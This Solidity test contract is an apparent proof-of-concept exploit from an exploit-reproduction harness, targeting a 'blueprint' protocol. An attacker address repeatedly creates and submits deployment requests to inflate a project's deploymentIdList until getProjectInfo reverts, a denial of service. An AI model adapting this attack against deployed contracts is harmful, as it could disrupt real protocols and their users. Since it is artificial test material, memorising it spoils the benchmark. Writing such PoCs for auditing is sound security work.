// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L07_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC);
    address constant LEGIT = address(0xB0B);

    function exploit() internal override {
        _victim(LEGIT);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        // Legit user creates a project with a deployment request
        bytes32 legitProject = bytes32(uint256(0x1111));
        vm.prank(LEGIT);
        blueprint.createProjectIDAndDeploymentRequest(legitProject, "proposal", "url");

        // Probe before: getProjectInfo for legit project must succeed
        bool okBefore = _probe(
            "getProjectInfo",
            address(blueprint),
            abi.encodeWithSignature("getProjectInfo(bytes32)", legitProject)
        );
        assertTrue(okBefore, "before probe failed");

        // Attacker creates a project and tries to inflate its deploymentIdList
        vm.startPrank(ATTACKER);
        bytes32 atkProject = bytes32(uint256(0x2222));
        bytes32 req = blueprint.createProjectIDAndDeploymentRequest(atkProject, "p", "u");
        blueprint.submitDeploymentRequest(atkProject, req);

        // Attempt repeated creation for same project, interleaving accept
        uint256 successes = 0;
        for (uint256 i = 0; i < 10; i++) {
            try blueprint.createProjectIDAndDeploymentRequest(atkProject, "p", "u") returns (bytes32 newReq) {
                successes++;
                blueprint.submitDeploymentRequest(atkProject, newReq);
            } catch {}
        }
        vm.stopPrank();

        // The vulnerability would require the list to grow beyond 1
        (,, bytes32[] memory list) = blueprint.getProjectInfo(atkProject);
        assertGt(list.length, 1, "deploymentIdList did not grow");

        // Probe after: fresh legitimate operation on the attacked project
        bool okAfter = _probe(
            "getProjectInfo",
            address(blueprint),
            abi.encodeWithSignature("getProjectInfo(bytes32)", atkProject)
        );
        assertFalse(okAfter, "after probe should revert");
    }
}
